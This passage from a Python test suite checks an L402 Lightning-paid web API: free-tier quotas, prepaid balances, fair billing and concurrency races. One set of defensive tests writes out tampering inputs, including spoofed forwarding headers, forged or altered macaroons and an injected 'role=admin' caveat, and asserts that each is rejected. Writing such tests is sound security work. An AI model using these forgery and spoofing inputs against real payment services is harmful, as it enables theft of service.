        assert app.state.store.free_quota("testclient").remaining == 5

        fetcher.error = FetchError("upstream down")
        assert client.post("/v1/clean-markdown", json=payload).status_code == 502
        assert app.state.store.free_quota("testclient").remaining == 4
        fetcher.error = UpstreamTimeoutError("too slow")
        assert client.post("/v1/clean-markdown", json=payload).status_code == 502
        assert app.state.store.free_quota("testclient").remaining == 3
        # A 422 extraction error after a successful fetch also consumes its accepted slot.
        fetcher.error = None
        fetcher._html = "<html><head><title>Empty</title></head><body><script>var x=1;</script></body></html>"
        empty = client.post("/v1/clean-markdown", json=payload)
        assert empty.status_code == 422 and empty.json()["error"] == "no_extractable_content"
        assert app.state.store.free_quota("testclient").remaining == 2

        # Web search with a malformed upstream page fails with 502 and consumes its slot.
        search_app = make_app(settings, fetcher=FakeFetcher(html="<html><body>unexpected</body></html>"), auditor=FakeAuditor())
        with TestClient(search_app) as search_client:
            failed = search_client.post("/v1/web-search", json={"query": "hello"})
            assert failed.status_code == 502
            assert failed.json()["error"] == "search_upstream_failed"
            assert search_app.state.store.free_quota("testclient").remaining == 1
            # The remaining slot pays for a successful call and is reported in the headers.
            fetcher.error = None
            fetcher._html = SAMPLE_ARTICLE_HTML
            ok = client.post("/v1/clean-markdown", json=payload)
            assert ok.status_code == 200
            assert ok.headers["x-free-calls-remaining"] == "0"


def test_free_tier_spoofed_forwarded_for_headers_are_ignored(tmp_path: Path) -> None:
    settings = make_free_settings(tmp_path, trust_proxy_headers=False)
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor())
    payload = {"url": "https://example.com/article"}
    with TestClient(app) as client:
        for index in range(5):
            headers = {
                "X-Forwarded-For": f"203.0.113.{index}",
                "CF-Connecting-IP": f"198.51.100.{index}",
                "X-Real-IP": f"192.0.2.{index}",
            }
            response = client.post("/v1/clean-markdown", json=payload, headers=headers)
            assert response.status_code == 200, response.text
        blocked = client.post(
            "/v1/clean-markdown",
            json={"url": "https://example.com/other"},
            headers={"X-Forwarded-For": "203.0.113.99", "CF-Connecting-IP": "198.51.100.99"},
        )
        assert blocked.status_code == 402
        assert blocked.json()["reason"] == "free_tier_exhausted"


def test_free_tier_trusted_proxy_ipv6_normalization_and_window_boundary(tmp_path: Path) -> None:
    settings = make_free_settings(
        tmp_path,
        trust_proxy_headers=True,
        free_tier_window_seconds=86_400,
        rate_limit_requests=10_000,
    )
    clock = [1_700_000_000.0]
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor(), now_fn=lambda: clock[0])
    payload = {"url": "https://example.com/article"}
    with TestClient(app, client=("127.0.0.1", 50000)) as client:
        ip_a = {"X-Forwarded-For": "2001:db8::1"}
        for index in range(5):
            assert client.post(
                "/v1/clean-markdown",
                json={"url": f"https://example.com/article-{index}"},
                headers=ip_a,
            ).status_code == 200
        sixth = client.post("/v1/clean-markdown", json={"url": "https://example.com/article-5"}, headers=ip_a)
        assert sixth.status_code == 402 and sixth.json()["reason"] == "free_tier_exhausted"

        # The same IPv6 address written in expanded form shares the same quota.
        # The trusted proxy appends the real client on the right; the left entry is a spoof.
        expanded = {"X-Forwarded-For": "10.0.0.1, 2001:0db8:0:0:0:0:0:1"}
        same_ip = client.post("/v1/clean-markdown", json={"url": "https://example.com/article-6"}, headers=expanded)
        assert same_ip.status_code == 402 and same_ip.json()["reason"] == "free_tier_exhausted"

        # A different host inside the same /48 shares the free-tier bucket.
        same_prefix = {"X-Forwarded-For": "2001:db8::2"}
        shared = client.post("/v1/clean-markdown", json={"url": "https://example.com/article-7"}, headers=same_prefix)
        assert shared.status_code == 402 and shared.json()["reason"] == "free_tier_exhausted"

        # A client in a different /48 prefix has its own quota.
        other = {"X-Forwarded-For": "2001:db9::1"}
        other_response = client.post("/v1/clean-markdown", json={"url": "https://example.com/article-0"}, headers=other)
        assert other_response.status_code == 200
        assert other_response.headers["x-free-calls-remaining"] == "4"

        # One second before the 24-hour boundary the quota is still exhausted ...
        clock[0] += 86_399
        still_blocked = client.post("/v1/clean-markdown", json={"url": "https://example.com/article-8"}, headers=ip_a)
        assert still_blocked.status_code == 402 and still_blocked.json()["reason"] == "free_tier_exhausted"
        # ... and at the boundary the oldest call leaves the rolling window.
        clock[0] += 1
        rolled = client.post("/v1/clean-markdown", json={"url": "https://example.com/article-9"}, headers=ip_a)
        assert rolled.status_code == 200, rolled.text
        assert rolled.headers["x-free-calls-remaining"] == "4"


def test_free_tier_disabled_reports_missing_authorization(tmp_path: Path) -> None:
    settings = make_settings(tmp_path, free_calls_per_window=0)
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor())
    with TestClient(app) as client:
        response = client.post("/v1/clean-markdown", json={"url": "https://example.com/article"})
        assert response.status_code == 402
        assert response.json()["reason"] == "missing_authorization"
        assert "x-free-calls-remaining" not in response.headers


def test_free_tier_concurrent_reservations_never_exceed_limit(tmp_path: Path) -> None:
    db = tmp_path / "api_state.db"
    StateStore(db, 15.0, free_calls_per_window=5, free_tier_window_seconds=86_400).initialize()

    def reserve(_: int) -> Any:
        store = StateStore(db, 15.0, free_calls_per_window=5, free_tier_window_seconds=86_400)
        return store.reserve_free_call("203.0.113.50")

    with ThreadPoolExecutor(max_workers=12) as pool:
        results = list(pool.map(reserve, range(12)))
    granted = [item for item in results if item is not None]
    assert len(granted) == 5
    store = StateStore(db, 15.0, free_calls_per_window=5, free_tier_window_seconds=86_400)
    assert store.free_quota("203.0.113.50").remaining == 0
    for reservation in granted:
        store.commit_free_call(reservation.reservation_id)
    assert store.free_quota("203.0.113.50").remaining == 0
    assert db_rows(tmp_path, "SELECT COUNT(*) AS n FROM free_calls WHERE status = 'used'") == [{"n": 5}]


# ---------------------------------------------------------------------------
# Prepaid L402 credit, top-up and tampering
# ---------------------------------------------------------------------------


def test_topup_activation_balance_deductions_and_insufficient_balance(tmp_path: Path) -> None:
    settings = make_settings(tmp_path)
    fetcher = RoutingFetcher()
    renderer = FakeRenderer()
    app = make_app(settings, fetcher=fetcher, auditor=FakeAuditor(), renderer=renderer)
    with TestClient(app) as client:
        # Invalid top-up amounts and extra fields are rejected before any invoice is made.
        for bad in ({"amount_sats": 0}, {"amount_sats": -100}, {"amount_sats": 7}, {"amount_sats": 100000},
                    {"amount_sats": 100, "extra": 1}, {"amount_sats": "100"}, {}):
            response = client.post("/v1/topup", json=bad)
            assert response.status_code == 422, (bad, response.text)
            assert response.json()["error"] == "validation_error"

        challenge_response = client.post("/v1/topup", json={"amount_sats": 100})
        assert challenge_response.status_code == 402, challenge_response.text
        challenge = challenge_response.json()
        assert challenge["token_kind"] == "prepaid"
        assert challenge["endpoint"] == "/v1/topup" and challenge["method"] == "POST"
        assert challenge["price_sats"] == 100 and challenge["currency"] == "sat"
        assert challenge["reason"] == "missing_authorization"
        assert challenge["expires_at"].endswith("Z") and challenge["invoice_expires_at"].endswith("Z")
        assert 1 <= challenge["invoice_expires_in_seconds"] <= 300
        assert challenge["expires_in_seconds"] > challenge["invoice_expires_in_seconds"]
        assert challenge["expires_in_seconds"] <= settings.prepaid_macaroon_expiry_seconds
        assert challenge["topup"]["amounts_sats"] == [5000, 500, 100]
        assert len(challenge["instructions"]) == 4
        assert "No account, credit card or KYC is required" in challenge["instructions"][3]
        assert "5,000-sat" in challenge["instructions"][3] and "satsforge-mcp" in challenge["instructions"][3]
        assert f"Authorization: L402 {challenge['macaroon']}:{TEST_PREIMAGE}" in " ".join(challenge["instructions"])
        assert challenge_response.headers["www-authenticate"].startswith('L402 macaroon="')
        topup_macaroon = Macaroon.deserialize(challenge["macaroon"])
        caveats = {c.caveat_id.split("=", 1)[0]: c.caveat_id.split("=", 1)[1] for c in topup_macaroon.caveats}
        assert set(caveats) == {"kind", "payment_id", "payment_hash", "amount_sats", "resource", "expires_at", "invoice_expires_at", "kid"}
        assert caveats["kind"] == "prepaid" and caveats["amount_sats"] == "100" and caveats["resource"] == "prepaid"
        assert caveats["payment_hash"] == TEST_PAYMENT_HASH

        # An unpaid or unactivated prepaid macaroon is refused on paid endpoints.
        pre = client.post("/v1/clean-markdown", json={"url": "https://example.com/article"}, headers=auth_headers(challenge))
        assert pre.status_code == 402 and pre.json()["reason"] == "prepaid_not_activated"
        assert app.state.store.prepaid_balance(caveats["payment_id"]) is None
        assert fetcher.calls == []

        # Activation: repeat the top-up request with the macaroon and preimage.
        activated = client.post("/v1/topup", json={"amount_sats": 100}, headers=auth_headers(challenge))
        assert activated.status_code == 200, activated.text
        body = activated.json()
        assert body["status"] == "active" and body["amount_sats"] == 100 and body["balance_sats"] == 100
        assert body["payment_id"] == caveats["payment_id"]
        assert activated.headers["x-l402-balance-remaining"] == "100"
        assert activated.headers["x-l402-paid-sats"] == "100"
        assert "no-store" in activated.headers["cache-control"]
        assert app.state.store.total_sats == 100
        assert app.state.store.payment_count == 1
        assert db_rows(tmp_path, "SELECT kind, endpoint, amount_sats FROM payments") == [
            {"kind": "prepaid_topup", "endpoint": "/v1/topup", "amount_sats": 100}
        ]

        # Repeating activation is idempotent: no second credit and no second Paid-Sats header.
        again = client.post("/v1/topup", json={"amount_sats": 100}, headers=auth_headers(challenge))
        assert again.status_code == 200
        assert again.json()["balance_sats"] == 100
        assert again.headers["x-l402-balance-remaining"] == "100"
        assert "x-l402-paid-sats" not in again.headers
        assert app.state.store.total_sats == 100 and app.state.store.payment_count == 1

        headers = auth_headers(challenge)
        # render-extract 35 sats: 100 -> 65
        rendered = client.post(
            "/v1/render-extract",
            json={"url": "https://example.com/app", "selectors": {"price": ".price"}},
            headers=headers,
        )
        assert rendered.status_code == 200, rendered.text
        assert rendered.headers["x-l402-balance-remaining"] == "65"
        assert rendered.headers["x-l402-paid-sats"] == "35"
        assert rendered.json()["structured"] == {"price": "€19.99"}

        # render-extract 35 sats: 65 -> 30
        second = client.post("/v1/render-extract", json={"url": "https://example.com/app"}, headers=headers)
        assert second.status_code == 200
        assert second.headers["x-l402-balance-remaining"] == "30"
        assert second.json()["structured"] is None

        # web-search 20 sats: 30 -> 10 (the search goes through SSRF-safe fetcher paths)
        searched = client.post("/v1/web-search", json={"query": "lightning l402", "max_results": 2}, headers=headers)
        assert searched.status_code == 200, searched.text
        assert searched.headers["x-l402-balance-remaining"] == "10"
        assert searched.json()["result_count"] == 2

        # extract-metadata 5 sats: 10 -> 5
        meta = client.post("/v1/extract-metadata", json={"url": "https://example.com/article"}, headers=headers)
        assert meta.status_code == 200
        assert meta.headers["x-l402-balance-remaining"] == "5"

        # clean-markdown costs 10 sats, only 5 remain -> 402 prepaid_insufficient_balance.
        calls_before = len(fetcher.calls)
        insufficient = client.post("/v1/clean-markdown", json={"url": "https://example.com/article"}, headers=headers)
        assert insufficient.status_code == 402, insufficient.text
        assert insufficient.json()["reason"] == "prepaid_insufficient_balance"
        assert insufficient.json()["prepaid_balance_sats"] == 5
        assert insufficient.headers["x-l402-balance-remaining"] == "5"
        assert len(fetcher.calls) == calls_before  # rejected before the upstream fetch

        # extract-metadata (5 sats) drains the balance to exactly 0.
        final = client.post("/v1/extract-metadata", json={"url": "https://example.com/article"}, headers=headers)
        assert final.status_code == 200
        assert final.headers["x-l402-balance-remaining"] == "0"
        assert app.state.store.prepaid_balance(caveats["payment_id"]) == 0
        # Top-up revenue is booked once; charges draw down the balance instead of adding revenue.
        assert app.state.store.total_sats == 100
        assert db_rows(tmp_path, "SELECT COUNT(*) AS n, COALESCE(SUM(amount_sats), 0) AS s FROM prepaid_charges") == [
            {"n": 5, "s": 100}
        ]
        assert db_rows(tmp_path, "SELECT COUNT(*) AS n FROM prepaid_holds") == [{"n": 0}]
        zero = client.post("/v1/extract-metadata", json={"url": "https://example.com/article"}, headers=headers)
        assert zero.status_code == 402 and zero.json()["reason"] == "prepaid_insufficient_balance"
        assert zero.headers["x-l402-balance-remaining"] == "0"
        assert TEST_PREIMAGE not in db_dump(tmp_path)


def test_topup_does_not_consume_free_calls_and_respects_free_tier_off(tmp_path: Path) -> None:
    settings = make_free_settings(tmp_path)
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor())
    with TestClient(app) as client:
        challenge_response = client.post("/v1/topup", json={"amount_sats": 500})
        assert challenge_response.status_code == 402
        challenge = challenge_response.json()
        assert challenge["price_sats"] == 500
        assert app.state.store.free_quota("testclient").remaining == 5
        activated = client.post("/v1/topup", json={"amount_sats": 500}, headers=auth_headers(challenge))
        assert activated.status_code == 200
        assert activated.json()["balance_sats"] == 525
        assert app.state.store.free_quota("testclient").remaining == 5
        # Top-up requests never get free-call headers.
        assert "x-free-calls-remaining" not in activated.headers


def test_prepaid_unactivated_and_wrong_amount_requests(tmp_path: Path) -> None:
    settings = make_settings(tmp_path)
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor())
    with TestClient(app) as client:
        challenge = request_challenge(client, "/v1/topup", {"amount_sats": 100})
        # Same macaroon used with a different requested amount.
        mismatch = client.post("/v1/topup", json={"amount_sats": 500}, headers=auth_headers(challenge))
        assert mismatch.status_code == 401 and _strip_agent_fields(mismatch.json()) == UNAUTHORIZED_BODY
        assert app.state.store.prepaid_status(challenge["macaroon"]) is None
        # A single-use macaroon is not accepted by the top-up endpoint.
        single = request_challenge(client, "/v1/clean-markdown", {"url": "https://example.com/article"})
        wrong_kind = client.post("/v1/topup", json={"amount_sats": 100}, headers=auth_headers(single))
        assert wrong_kind.status_code == 401 and _strip_agent_fields(wrong_kind.json()) == UNAUTHORIZED_BODY
        # A prepaid macaroon is never valid on the single-use scan of a paid endpoint before activation.
        assert app.state.store.total_sats == 0


def test_prepaid_and_single_use_macaroon_tampering(tmp_path: Path) -> None:
    settings = make_settings(tmp_path, prepaid_macaroon_expiry_seconds=2592000)
    clock = [1_700_000_000.0]
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor(), now_fn=lambda: clock[0])
    with TestClient(app) as client:
        topup = request_challenge(client, "/v1/topup", {"amount_sats": 100})
        macaroon = Macaroon.deserialize(topup["macaroon"])
        caveats = {c.caveat_id.split("=", 1)[0]: c.caveat_id.split("=", 1)[1] for c in macaroon.caveats}
        payment_id = caveats["payment_id"]
        base_caveats = dict(caveats)
        url_payload = {"url": "https://example.com/article"}

        # 1. Forged macaroon signed with an attacker-controlled key.
        forged_key = make_macaroon(f"l402:{payment_id}", base_caveats, key=OTHER_PREIMAGE)
        r = client.post("/v1/topup", json={"amount_sats": 100}, headers={"Authorization": f"L402 {forged_key}:{TEST_PREIMAGE}"})
        assert r.status_code == 401 and _strip_agent_fields(r.json()) == UNAUTHORIZED_BODY

        # 2. Valid signature but an extra unknown caveat (privilege escalation attempt).
        escalate = make_macaroon(f"l402:{payment_id}", base_caveats, extra=["role=admin"])
        r = client.post("/v1/topup", json={"amount_sats": 100}, headers={"Authorization": f"L402 {escalate}:{TEST_PREIMAGE}"})
        assert r.status_code == 401 and _strip_agent_fields(r.json()) == UNAUTHORIZED_BODY

        # 3. Duplicate caveat added by an attacker with a valid signature.
        duplicate = make_macaroon(f"l402:{payment_id}", base_caveats, extra=["amount_sats=5000"])
        r = client.post("/v1/topup", json={"amount_sats": 100}, headers={"Authorization": f"L402 {duplicate}:{TEST_PREIMAGE}"})
        assert r.status_code == 401 and _strip_agent_fields(r.json()) == UNAUTHORIZED_BODY

        # 4. Modified amount_sats with a valid signature is checked against the requested amount.
        altered_caveats = dict(base_caveats)
        altered_caveats["amount_sats"] = "5000"
        altered = make_macaroon(f"l402:{payment_id}", altered_caveats)
        r = client.post("/v1/topup", json={"amount_sats": 100}, headers={"Authorization": f"L402 {altered}:{TEST_PREIMAGE}"})
        assert r.status_code == 401 and _strip_agent_fields(r.json()) == UNAUTHORIZED_BODY
        # And the altered macaroon cannot credit 5000 either until a 5000 invoice is proven; body 5000
        # does not match the original payment_hash invoice in production, and here the payment_id is locked
        # only after a valid request. The ledger must still show zero revenue so far.
        assert app.state.store.total_sats == 0

        # 5. Resource swapped to prepaid on a single-use token shape.
        swapped_id = uuid.uuid4().hex
        swapped = make_macaroon(
            f"l402:{swapped_id}",
            {
                "payment_id": swapped_id,
                "payment_hash": TEST_PAYMENT_HASH,
                "amount_sats": "100",
                "resource": "prepaid",
                "expires_at": str(int(clock[0]) + 600),
            },
        )
        r = client.post("/v1/topup", json={"amount_sats": 100}, headers={"Authorization": f"L402 {swapped}:{TEST_PREIMAGE}"})
        assert r.status_code == 401 and _strip_agent_fields(r.json()) == UNAUTHORIZED_BODY

        # 6. Byte-tampered serialization.
        broken = topup["macaroon"][:-4] + "AAAA"
        r = client.post("/v1/topup", json={"amount_sats": 100}, headers={"Authorization": f"L402 {broken}:{TEST_PREIMAGE}"})
        assert r.status_code == 401 and _strip_agent_fields(r.json()) == UNAUTHORIZED_BODY

        # 7. Wrong preimage for a valid macaroon.
        r = client.post("/v1/topup", json={"amount_sats": 100}, headers={"Authorization": f"L402 {topup['macaroon']}:{'0' * 64}"})
        assert r.status_code == 401 and _strip_agent_fields(r.json()) == UNAUTHORIZED_BODY

        # The real macaroon still works and is not damaged by failed attempts.
        ok = client.post("/v1/topup", json={"amount_sats": 100}, headers=auth_headers(topup))
        assert ok.status_code == 200 and ok.json()["balance_sats"] == 100
        assert app.state.store.total_sats == 100

        # 8. Single-use token for clean-markdown cannot pay for render-extract or a top-up.
        single = request_challenge(client, "/v1/clean-markdown", url_payload)
        on_render = client.post("/v1/render-extract", json={"url": "https://example.com/app"}, headers=auth_headers(single))
        assert on_render.status_code == 401 and _strip_agent_fields(on_render.json()) == UNAUTHORIZED_BODY
        # 9. Single-use macaroon with an inflated price is rejected by the price check.
        single_mac = Macaroon.deserialize(single["macaroon"])
        single_caveats = {c.caveat_id.split("=", 1)[0]: c.caveat_id.split("=", 1)[1] for c in single_mac.caveats}
        inflated_caveats = dict(single_caveats)
        inflated_caveats["amount_sats"] = "1"
        inflated = make_macaroon(f"l402:{single_caveats['payment_id']}", inflated_caveats)
        wrong_price = client.post("/v1/clean-markdown", json=url_payload, headers={"Authorization": f"L402 {inflated}:{TEST_PREIMAGE}"})
        assert wrong_price.status_code == 401 and _strip_agent_fields(wrong_price.json()) == UNAUTHORIZED_BODY

        # 10. Expired top-up token for a settled invoice is recovered once.
        pending = request_challenge(client, "/v1/topup", {"amount_sats": 100})
        clock[0] += settings.prepaid_macaroon_expiry_seconds + 1
        recovered = client.post("/v1/topup", json={"amount_sats": 100}, headers=auth_headers(pending))
        assert recovered.status_code == 200
        assert recovered.json()["status"] == "active" and recovered.json()["balance_sats"] == 100
        # The earlier token is expired for paid endpoints too.
        expired_paid = client.post("/v1/clean-markdown", json=url_payload, headers=auth_headers(topup))
        assert expired_paid.status_code == 401 and _strip_agent_fields(expired_paid.json()) == UNAUTHORIZED_BODY
        assert app.state.store.total_sats == 200
        assert app.state.store.prepaid_balance(payment_id) == 100


def test_prepaid_concurrent_topup_activation_is_credited_once(tmp_path: Path) -> None:
    settings = make_settings(tmp_path)
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor())
    with TestClient(app) as client:
        challenge = request_challenge(client, "/v1/topup", {"amount_sats": 100})

    async def scenario() -> None:
        transport = httpx.ASGITransport(app=app)
        async with httpx.AsyncClient(transport=transport, base_url=PUBLIC_BASE) as client:
            headers = auth_headers(challenge)
            responses = await asyncio.gather(
                *[client.post("/v1/topup", json={"amount_sats": 100}, headers=headers) for _ in range(10)]
            )
        statuses = [r.status_code for r in responses]
        assert statuses.count(200) >= 1
        assert all(status in (200, 402) for status in statuses)
        for response in responses:
            if response.status_code == 402:
                assert response.json()["reason"] == "token_in_use"
            else:
                assert response.json()["balance_sats"] == 100
        paid_headers = [r for r in responses if r.status_code == 200 and "x-l402-paid-sats" in r.headers]
        assert len(paid_headers) == 1
        assert app.state.store.total_sats == 100
        assert db_rows(tmp_path, "SELECT COUNT(*) AS n FROM payments") == [{"n": 1}]
        assert db_rows(tmp_path, "SELECT COUNT(*) AS n FROM prepaid_macaroons") == [{"n": 1}]

    asyncio.run(scenario())


# ---------------------------------------------------------------------------
# Concurrency / double-spend regressions
# ---------------------------------------------------------------------------


def test_state_store_threaded_single_use_token_race(tmp_path: Path) -> None:
    db = tmp_path / "api_state.db"
    StateStore(db, 15.0).initialize()

    def reserve(_: int) -> str:
        store = StateStore(db, 15.0)
        return store.reserve_token(
            payment_id="race-token",
            payment_hash=TEST_PAYMENT_HASH,
            endpoint="/v1/clean-markdown",
            amount_sats=10,
            provider="demo",
        )

    with ThreadPoolExecutor(max_workers=12) as pool:
        results = list(pool.map(reserve, range(12)))
    assert results.count("reserved") == 1
    assert set(results) <= {"reserved", "in_flight", "already_used"}
    store = StateStore(db, 15.0)
    settled = store.settle_token("race-token", btc_eur_rate=75_000.0)
    assert settled is not None and settled.total_sats == 10
    assert store.settle_token("race-token") is None
    assert store.total_sats == 10 and store.payment_count == 1


def test_state_store_threaded_prepaid_holds_prevent_overdraft(tmp_path: Path) -> None:
    db = tmp_path / "api_state.db"
    store = StateStore(db, 15.0)
    assert store.lock_prepaid_activation("prepaid-race") == "locked"
    store.activate_prepaid(
        payment_id="prepaid-race", payment_hash=TEST_PAYMENT_HASH, amount_sats=100, provider="demo", btc_eur_rate=75_000.0
    )

    def hold(_: int) -> Any:
        worker_store = StateStore(db, 15.0)
        return worker_store.reserve_prepaid_hold(payment_id="prepaid-race", endpoint="/v1/render-extract", amount_sats=35)

    with ThreadPoolExecutor(max_workers=12) as pool:
        results = list(pool.map(hold, range(12)))
    allowed = [item for item in results if item.allowed]
    denied = [item for item in results if not item.allowed]
    assert len(allowed) == 2 and len(denied) == 10
    assert all(item.balance_sats == 100 for item in results)
    assert store.prepaid_balance("prepaid-race") == 100  # holds do not deduct yet
    for item in allowed:
        charge = store.settle_prepaid_hold(item.hold_id)
        assert charge is not None and charge.amount_sats == 35
    assert store.prepaid_balance("prepaid-race") == 30
    assert store.settle_prepaid_hold(allowed[0].hold_id) is None  # settle is single-shot
    assert db_rows(tmp_path, "SELECT COUNT(*) AS n FROM prepaid_charges") == [{"n": 2}]
    assert db_rows(tmp_path, "SELECT COUNT(*) AS n FROM prepaid_holds") == [{"n": 0}]


async def test_api_concurrent_same_single_use_token_only_one_wins(tmp_path: Path) -> None:
    settings = make_settings(tmp_path, rate_limit_requests=10_000)
    fetcher = SlowFetcher(delay=0.05)
    renderer = FakeRenderer()
    app = make_app(settings, fetcher=fetcher, auditor=FakeAuditor(), renderer=renderer)
    payload = {"url": "https://example.com/article"}
    transport = httpx.ASGITransport(app=app)
    async with httpx.AsyncClient(transport=transport, base_url=PUBLIC_BASE) as client:
        challenge_response = await client.post("/v1/clean-markdown", json=payload)
        assert challenge_response.status_code == 402
        challenge = challenge_response.json()
        headers = auth_headers(challenge)
        responses = await asyncio.gather(
            *[client.post("/v1/clean-markdown", json=payload, headers=headers) for _ in range(10)]
        )
    statuses = [r.status_code for r in responses]
    assert statuses.count(200) == 1, statuses
    for response in responses:
        if response.status_code != 200:
            assert response.status_code == 401
            assert _strip_agent_fields(response.json()) == UNAUTHORIZED_BODY
    assert app.state.store.total_sats == 10
    assert app.state.store.payment_count == 1
    assert db_rows(tmp_path, "SELECT status, COUNT(*) AS n FROM tokens GROUP BY status") == [{"status": "spent", "n": 1}]
    assert len(db_rows(tmp_path, "SELECT * FROM payments")) == 1


async def test_api_concurrent_prepaid_calls_never_overdraw_balance(tmp_path: Path) -> None:
    settings = make_settings(
        tmp_path,
        rate_limit_requests=10_000,
        max_open_invoices_per_ip=20,
        max_open_invoices_per_network=20,
        max_open_invoices_per_prefix=20,
        max_invoices_per_ip_per_hour=100,
        max_invoices_per_prefix_per_hour=100,
        unpaid_max_open_invoices_per_network=100,
        unpaid_max_invoices_per_network_per_hour=100,
    )
    renderer = FakeRenderer(delay=0.05)
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor(), renderer=renderer)
    transport = httpx.ASGITransport(app=app)
    async with httpx.AsyncClient(transport=transport, base_url=PUBLIC_BASE) as client:
        challenge = (await client.post("/v1/topup", json={"amount_sats": 100})).json()
        headers = auth_headers(challenge)
        activated = await client.post("/v1/topup", json={"amount_sats": 100}, headers=headers)
        assert activated.status_code == 200
        payload = {"url": "https://example.com/app"}
        responses = await asyncio.gather(
            *[client.post("/v1/render-extract", json=payload, headers=headers) for _ in range(10)]
        )
    ok = [r for r in responses if r.status_code == 200]
    denied = [r for r in responses if r.status_code == 402]
    assert len(ok) == 2, [r.status_code for r in responses]
    assert len(denied) == 8
    assert all(r.json()["reason"] == "prepaid_insufficient_balance" for r in denied)
    balances = sorted(int(r.headers["x-l402-balance-remaining"]) for r in ok)
    assert balances == [30, 65]
    assert app.state.store.prepaid_balance(macaroon_payment_id(challenge)) == 30
    assert db_rows(tmp_path, "SELECT COUNT(*) AS n, COALESCE(SUM(amount_sats), 0) AS s FROM prepaid_charges") == [{"n": 2, "s": 70}]
    assert db_rows(tmp_path, "SELECT COUNT(*) AS n FROM prepaid_holds") == [{"n": 0}]
    assert db_rows(tmp_path, "SELECT balance_sats FROM prepaid_macaroons") == [{"balance_sats": 30}]
    assert app.state.store.total_sats == 100


# ---------------------------------------------------------------------------
# Fair billing
# ---------------------------------------------------------------------------


def test_fair_billing_failed_single_use_and_prepaid_calls_are_not_charged(tmp_path: Path) -> None:
    settings = make_settings(tmp_path)
    fetcher = FakeFetcher()
    renderer = FakeRenderer()
    app = make_app(settings, fetcher=fetcher, auditor=FakeAuditor(), renderer=renderer)
    payload = {"url": "https://example.com/article"}
    with TestClient(app) as client:
        challenge = request_challenge(client, "/v1/clean-markdown", payload)
        headers = auth_headers(challenge)

        fetcher.error = FetchError("upstream down")
        failed = client.post("/v1/clean-markdown", json=payload, headers=headers)
        assert failed.status_code == 502
        assert failed.json()["error"] == "upstream_fetch_failed"
        assert "x-l402-paid-sats" not in failed.headers
        assert app.state.store.total_sats == 0
        assert app.state.store.is_consumed(macaroon_payment_id(challenge)) is False
        assert db_rows(tmp_path, "SELECT COUNT(*) AS n FROM tokens") == [{"n": 0}]

        fetcher.error = UpstreamTimeoutError("too slow")
        timeout = client.post("/v1/clean-markdown", json=payload, headers=headers)
        assert timeout.status_code == 502
        assert timeout.json()["error"] == "upstream_timeout"
        assert app.state.store.total_sats == 0

        # The same token still works after the upstream recovers.
        fetcher.error = None
        recovered = client.post("/v1/clean-markdown", json=payload, headers=headers)
        assert recovered.status_code == 200, recovered.text
        assert recovered.headers["x-l402-paid-sats"] == "10"
        assert app.state.store.total_sats == 10
        replay = client.post("/v1/clean-markdown", json=payload, headers=headers)
        assert replay.status_code == 401 and _strip_agent_fields(replay.json()) == UNAUTHORIZED_BODY

        # Prepaid: failed render, failed search, failed fetch, failed extraction leave balance untouched.
        topup, _topup_id = prepaid_session(client)
        prepaid_headers = auth_headers(topup)

        renderer.error = RenderError("render failed")
        render_url = {"url": "https://example.com/app"}
        failed_render = client.post("/v1/render-extract", json=render_url, headers=prepaid_headers)
        assert failed_render.status_code == 502 and failed_render.json()["error"] == "render_failed"
        assert app.state.store.prepaid_balance(macaroon_payment_id(topup)) == 100
        renderer.error = None
        ok_render = client.post("/v1/render-extract", json=render_url, headers=prepaid_headers)
        assert ok_render.status_code == 200 and ok_render.headers["x-l402-balance-remaining"] == "65"

        fetcher.error = FetchError("upstream down")
        failed_fetch = client.post("/v1/clean-markdown", json=payload, headers=prepaid_headers)
        assert failed_fetch.status_code == 502
        assert app.state.store.prepaid_balance(macaroon_payment_id(topup)) == 65
        fetcher.error = None
        fetcher._html = "<html><head><title>Empty</title></head><body><script>var x=1;</script></body></html>"
        failed_extract = client.post("/v1/clean-markdown", json=payload, headers=prepaid_headers)
        assert failed_extract.status_code == 422
        assert app.state.store.prepaid_balance(macaroon_payment_id(topup)) == 65
        assert db_rows(tmp_path, "SELECT COUNT(*) AS n FROM prepaid_holds") == [{"n": 0}]

        fetcher._html = SAMPLE_ARTICLE_HTML
        # render unavailable (502) does not charge either.
        renderer.error = RenderUnavailableError("engine missing")
        unavailable = client.post("/v1/render-extract", json=render_url, headers=prepaid_headers)
        assert unavailable.status_code == 502 and unavailable.json()["error"] == "render_unavailable"
        assert unavailable.headers["x-l402-fair-billing"] == "all_parts_failed"
        assert app.state.store.prepaid_balance(macaroon_payment_id(topup)) == 65
        renderer.error = None
        # web-search with malformed upstream page does not charge.
        app.state.search._fetcher = FakeFetcher(html="<html><body>not a results page</body></html>")
        search_failed = client.post("/v1/web-search", json={"query": "hello"}, headers=prepaid_headers)
        assert search_failed.status_code == 502 and search_failed.json()["error"] == "search_upstream_failed"
        assert app.state.store.prepaid_balance(macaroon_payment_id(topup)) == 65
        final_ok = client.post("/v1/clean-markdown", json=payload, headers=prepaid_headers)
        assert final_ok.status_code == 200
        assert final_ok.headers["x-l402-balance-remaining"] == "55"
        assert db_rows(tmp_path, "SELECT COUNT(*) AS n, COALESCE(SUM(amount_sats), 0) AS s FROM prepaid_charges") == [{"n": 2, "s": 45}]


# ---------------------------------------------------------------------------
# POST /v1/render-extract and POST /v1/web-search
# ---------------------------------------------------------------------------


def test_render_extract_endpoint_returns_markdown_metadata_and_structured_data(tmp_path: Path) -> None:
    settings = make_settings(tmp_path)
    renderer = FakeRenderer(final_url="https://example.com/final-shop")
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor(), renderer=renderer)
    selectors = {"price": ".price", "titles": ["h2.title"], "missing": ".nope"}
    with TestClient(app) as client:
        payload = {"url": "https://example.com/app", "selectors": selectors}
        challenge = request_challenge(client, "/v1/render-extract", payload)
        assert app.state.store.total_sats == 0
        response = client.post("/v1/render-extract", json=payload, headers=auth_headers(challenge))
        assert response.status_code == 200, response.text
        data = response.json()
        assert data["requested_url"] == "https://example.com/app"
        assert data["url"] == "https://example.com/final-shop"
